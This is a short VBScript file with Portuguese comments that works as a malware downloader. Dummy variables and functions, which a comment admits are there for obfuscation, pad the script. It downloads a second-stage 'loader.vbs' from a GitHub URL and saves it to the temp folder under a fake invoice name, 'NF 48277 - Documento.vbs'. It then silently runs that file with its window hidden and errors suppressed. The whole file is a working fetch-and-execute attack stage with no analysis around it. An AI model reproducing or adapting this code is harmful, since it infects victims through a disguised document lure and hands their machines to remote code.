On Error Resume Next

' Variáveis inúteis para ofuscação
Dim dummyVar1, dummyVar2, dummyArray(5)
dummyVar1 = "abc"
dummyVar2 = 12345

Function dummyFunction()
    Dim i, sum
    sum = 0
    For i = 1 To 10
        sum = sum + i
    Next
    dummyFunction = sum
End Function

Sub dummySub()
    Dim x
    x = "nothing"
End Sub

dummyArray(0) = 1
dummyArray(1) = 2
dummyArray(2) = 3
dummyArray(3) = 4
dummyArray(4) = 5
dummyArray(5) = 6

' URL do arquivo
Dim url, arquivoDestino
url = "https://raw.githubusercontent.com/minhaclaro79-lab/test-lab/main/loader.vbs"

' Caminho temporário para salvar o arquivo baixado
arquivoDestino = CreateObject("WScript.Shell").ExpandEnvironmentStrings("%TEMP%") & "\NF 48277 - Documento.vbs"

Dim i, repeticoes
repeticoes = 4

For i = 1 To repeticoes
    Dim xHttp, bStrm
    Set xHttp = CreateObject("MSXML2.XMLHTTP")
    xHttp.Open "GET", url, False
    xHttp.Send

    If xHttp.Status = 200 Then
        Set bStrm = CreateObject("ADODB.Stream")
        bStrm.Type = 1 ' binário
        bStrm.Open
        bStrm.Write xHttp.ResponseBody
        bStrm.SaveToFile arquivoDestino, 2 ' sobrescrever se existir
        bStrm.Close
    End If

    Set xHttp = Nothing
    Set bStrm = Nothing
Next

' Executar o arquivo baixado
CreateObject("WScript.Shell").Run "wscript.exe """ & arquivoDestino & """", 0, False
